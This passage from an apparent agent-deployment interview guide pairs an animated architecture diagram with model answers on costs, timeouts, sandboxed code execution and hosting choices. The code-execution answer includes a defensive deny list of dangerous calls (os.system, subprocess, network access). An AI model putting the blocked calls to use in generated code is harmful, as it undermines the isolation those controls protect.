          <marker id="10-agent-infrastructure-15-15-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-15-15-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-15-15-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-15-15-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-15-15-dots)" opacity="0.55"/>
        <path class="dd-line-accent" d="M 482,112 V 129 Q 482,132 479,132 H 479 Q 476,132 476,135 V 176" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-15-15-arrow-accent)"/>
        <path class="dd-line-muted" d="M 445,260 V 272 Q 445,280 437,280 H 296 Q 288,280 288,288 V 356" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 488,260 V 288 Q 488,296 480,296 H 480 Q 472,296 472,304 V 356" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 531,260 V 304 Q 531,312 539,312 H 664 Q 672,312 672,320 V 356" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 292,420 V 436 Q 292,444 300,444 H 412 Q 420,444 420,452 V 520" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 492,420 V 452 Q 492,460 484,460 H 476 Q 468,460 468,468 V 520" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 676,424 V 468 Q 676,476 668,476 H 524 Q 516,476 516,484 V 520" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 485,604 V 624 H 480 V 668" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 437,736 V 748 Q 437,756 429,756 H 268 Q 260,756 260,764 V 840" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 480,736 V 764 Q 480,772 472,772 H 460 Q 452,772 452,780 V 840" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 523,736 V 780 Q 523,788 531,788 H 674 Q 682,788 682,796 V 832" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 237,904 V 928 Q 237,936 245,936 H 345 Q 353,936 353,944 V 1060" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 283,904 V 944 Q 283,952 291,952 H 347 a 6,6 0 0,1 12,0 H 533 Q 541,952 541,960 V 1060" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 417,904 V 960 Q 417,968 409,968 H 396 Q 388,968 388,976 V 1060" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 463,904 V 976 Q 463,984 471,984 H 535 a 6,6 0 0,1 12,0 H 568 Q 576,984 576,992 V 1060" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 641,916 V 992 Q 641,1000 633,1000 H 582 a 6,6 0 0,0 -12,0 H 547 a 6,6 0 0,0 -12,0 H 431 Q 423,1000 423,1008 V 1060" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path class="dd-line-muted" d="M 707,916 V 1008 Q 707,1016 699,1016 H 619 Q 611,1016 611,1024 V 1060" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-15-15-arrow)"/>
        <path data-motion-item data-step="2" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 482,112 V 129 Q 482,132 479,132 H 479 Q 476,132 476,135 V 176"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: Users (10K Concurrent)">
          <rect class="dd-mask" x="384" y="48" width="196" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="384" y="48" width="196" height="64" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="392" y="54" width="32" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="408" y="63" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">USER</text>
          <text class="dd-txt-ink" x="482" y="91" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Users (10K Concurrent)</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: CloudFront / ALB">
          <rect class="dd-mask" x="388" y="176" width="184" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="388" y="176" width="184" height="84" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="396" y="182" width="36" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="414" y="191" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CACHE</text>
          <text class="dd-txt-ink" x="480" y="215" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">CloudFront / ALB</text>
          <text class="dd-txt-muted" x="480" y="233" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(CDN for static, WebSocket</text>
          <text class="dd-txt-muted" x="480" y="246" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">pass-through)</text>
          <text class="dd-wm-accent" x="564" y="254" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: WS Server 1, WS Server 2, WS Server 20">
          <rect class="dd-mask" x="212" y="356" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="212" y="356" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="220" y="362" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="234" y="371" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="288" y="399" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">WS Server 1</text>
          <rect class="dd-mask" x="404" y="356" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="404" y="356" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="412" y="362" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="426" y="371" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="480" y="399" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">WS Server 2</text>
          <rect class="dd-mask" x="596" y="356" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="596" y="356" width="152" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="604" y="362" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="618" y="371" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">API</text>
          <text class="dd-txt-ink" x="672" y="393" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">WS Server 20</text>
          <text class="dd-txt-muted" x="672" y="411" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(~500 conns/pod)</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: Redis Cluster (3 nodes)">
          <rect class="dd-mask" x="376" y="520" width="204" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="376" y="520" width="204" height="84" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="384" y="526" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="402" y="535" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CACHE</text>
          <text class="dd-txt-ink" x="478" y="559" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Redis Cluster (3 nodes)</text>
          <text class="dd-txt-muted" x="478" y="577" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Active session state, rate</text>
          <text class="dd-txt-muted" x="478" y="590" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">limiting, semantic cache</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: SQS / RabbitMQ">
          <rect class="dd-mask" x="388" y="668" width="184" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="388" y="668" width="184" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="396" y="674" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="410" y="683" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="480" y="705" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">SQS / RabbitMQ</text>
          <text class="dd-txt-muted" x="480" y="723" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Priority Agent Job Queue)</text>
        </g>
        <g data-motion-item data-step="6" aria-label="Stage 6: Agent Worker 1, Agent Worker 2, Agent Worker 40">
          <rect class="dd-mask" x="184" y="840" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="184" y="840" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="192" y="846" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="206" y="855" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="260" y="883" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Worker 1</text>
          <rect class="dd-mask" x="376" y="840" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="376" y="840" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="384" y="846" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="398" y="855" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="452" y="883" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Worker 2</text>
          <rect class="dd-mask" x="568" y="832" width="212" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="568" y="832" width="212" height="84" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="576" y="838" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="590" y="847" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="674" y="871" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Agent Worker 40</text>
          <text class="dd-txt-muted" x="674" y="889" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(20 concurrent agents/pod = 800</text>
          <text class="dd-txt-muted" x="674" y="902" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">total)</text>
        </g>
        <g data-motion-item data-step="7" aria-label="Stage 7: PostgreSQL, S3">
          <rect class="dd-mask" x="308" y="1060" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="308" y="1060" width="152" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="316" y="1066" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="330" y="1075" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">DB</text>
          <text class="dd-txt-ink" x="384" y="1097" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">PostgreSQL</text>
          <text class="dd-txt-muted" x="384" y="1115" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Conversations)</text>
          <rect class="dd-mask" x="500" y="1060" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="500" y="1060" width="152" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="508" y="1066" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="526" y="1075" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">STORE</text>
          <text class="dd-txt-ink" x="576" y="1097" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">S3</text>
          <text class="dd-txt-muted" x="576" y="1115" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Artifacts)</text>
        </g>
        <line class="dd-rule" x1="40" y1="1160" x2="920" y2="1160" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="1176" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-input" x="40" y="1188" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="1196" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-focal" x="150" y="1188" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="170" y="1196" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
        <rect class="dd-box-backend" x="270" y="1188" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="290" y="1196" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-store" x="385" y="1188" width="14" height="10" rx="2" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
        <text class="dd-txt-muted" x="405" y="1196" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Store / state</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>7</span> of 7</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### Q2: "How would you reduce agent costs by 50% without degrading quality?"

**Model Answer:**

```
STRATEGY (ordered by impact):

1. MODEL ROUTING (saves 30-40%)
   - Classify requests into simple/medium/complex
   - Route 60% to Haiku, 30% to Sonnet, 10% to Opus
   - Train classifier on historical data + quality labels

2. SEMANTIC CACHING (saves 15-25%)
   - Cache responses for semantically similar queries
   - Works well for support agents (many similar questions)
   - 95% similarity threshold to avoid stale/wrong responses

3. CONTEXT WINDOW OPTIMIZATION (saves 10-15%)
   - Summarize old messages instead of sending full history
   - Truncate tool results (send first 2000 chars, not 50K)
   - Remove redundant system prompt sections per-turn

4. TOOL RESULT CACHING (saves 5-10%)
   - Cache search results, file reads, API calls
   - Per-tool TTL (search: 5min, file: 1min, weather: 30min)

5. EARLY TERMINATION (saves 5-10%)
   - Detect when agent is looping or not making progress
   - Cap max iterations (10 for simple tasks, 25 for complex)
   - If confidence is high after 1 LLM call, skip further steps

MEASUREMENT:
   Before: $100K/month
   After model routing: $62K (-38%)
   After caching: $48K (-22%)
   After context optimization: $42K (-13%)
   After tool caching: $39K (-7%)
   Total: 61% reduction, ~$39K/month
```

### Q3: "Your agent is timing out for 5% of requests. How do you debug and fix this?"

**Model Answer:**

```
DEBUGGING PROCESS:

1. INSTRUMENT
   - Add tracing to every agent step (LLM call, tool call, loop iteration)
   - Log: step_number, duration_ms, token_count, tool_name
   - Tag timed-out requests for analysis

2. ANALYZE
   - Are timeouts correlated with:
     a) Specific tools? (e.g., web_fetch timing out)
     b) Conversation length? (context window growing too large)
     c) Query complexity? (agent stuck in a loop)
     d) Time of day? (LLM API congestion)
     e) Specific users? (adversarial inputs)

3. COMMON CAUSES & FIXES:

   Tool timeouts:
   - Add per-tool timeouts (search: 10s, code_exec: 30s)
   - Implement circuit breakers (if tool fails 3x, disable temporarily)
   - Add fallback tools (if primary search fails, try secondary)

   Agent loops:
   - Set max_iterations (hard cap at 25)
   - Detect repetitive actions (same tool with same args)
   - Add "progress check" every 5 steps (is agent making progress?)

   Context window growth:
   - Summarize messages when conversation exceeds threshold
   - Truncate large tool results before adding to context
   - Limit conversation history to last N turns

   LLM API latency:
   - Implement request hedging (send to 2 providers, use first response)
   - Add adaptive timeouts (P95 * 2, not a fixed 30s)
   - Queue and retry with exponential backoff

4. PREVENTION:
   - Set overall request timeout with graceful degradation
   - Return partial results instead of nothing
   - Alert on P95 latency trends before they become P5 failures
```

### Q4: "How do you safely deploy an agent that can execute arbitrary code?"

**Model Answer:**

```
DEFENSE IN DEPTH:

Layer 1: INPUT VALIDATION
  - Sanitize user inputs before they reach the LLM
  - Block known prompt injection patterns
  - Rate limit code execution requests

Layer 2: LLM GUARDRAILS
  - System prompt restricts what code the agent should generate
  - Output classifiers check generated code before execution
  - Block dangerous patterns: os.system, subprocess, network calls

Layer 3: SANDBOX ISOLATION
  - Execute all code in Firecracker microVMs or E2B sandboxes
  - No network access (or allowlist only)
  - Read-only filesystem (except /tmp with size limit)
  - Memory limit (256MB), CPU limit (50%), time limit (30s)
  - No access to host filesystem, env vars, or secrets

Layer 4: RESOURCE LIMITS
  - Max file size for outputs (10MB)
  - Max execution time (30s per run, 5min per conversation)
  - Max concurrent sandboxes per user (3)
  - Rate limit: 10 code executions per minute per user

Layer 5: MONITORING & KILL SWITCH
  - Log all executed code and outputs
  - Alert on suspicious patterns (crypto mining, port scanning)
  - Global kill switch to disable code execution instantly
  - Human review queue for flagged executions

ARCHITECTURE:
  Agent --> Code Generation --> Safety Check --> Sandbox --> Result
                                    |
                                 Block if
                                 dangerous
```

### Q5: "Compare serverless vs container-based deployment for an agent with 3 LLM calls per request."

**Model Answer:**

```
ANALYSIS:

                    Serverless              Containers
                    (Lambda)                (ECS Fargate)
                    ---------               --------------
Latency:            Cold start 1-5s         Always warm
                    + 3 LLM calls (~9s)     + 3 LLM calls (~9s)
                    Total: 10-14s           Total: 9s

Cost at low scale:  Pay per invocation      Min 2 containers 24/7
(100 req/day)       ~$0.50/day              ~$5/day
                    WINNER

Cost at high scale: 100K invocations/day    50 containers
(100K req/day)      ~$500/day               ~$250/day
                                            WINNER

State:              Must externalize        Can keep in memory
                    (DynamoDB/Redis)         (with sticky sessions)

Streaming:          API Gateway WebSocket   Native WebSocket
                    (complex setup)         (simple)

Max duration:       15 minutes              Unlimited

Scaling:            Automatic (1000+ conc.) Manual HPA config


Complexity:         Low (managed)           Medium (K8s/ECS)

RECOMMENDATION:
  - <1000 req/day, no streaming: Serverless
  - >1000 req/day or streaming needed: Containers
  - Mix: Serverless for batch/async, containers for real-time
```

### Q6: "Design a multi-region agent deployment for global users."

**Model Answer:**

```html preview title="Q6: 'Design a multi-region agent deployment for global use"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Q6: &#x27;Design a multi-region agent deployment for global use</title>
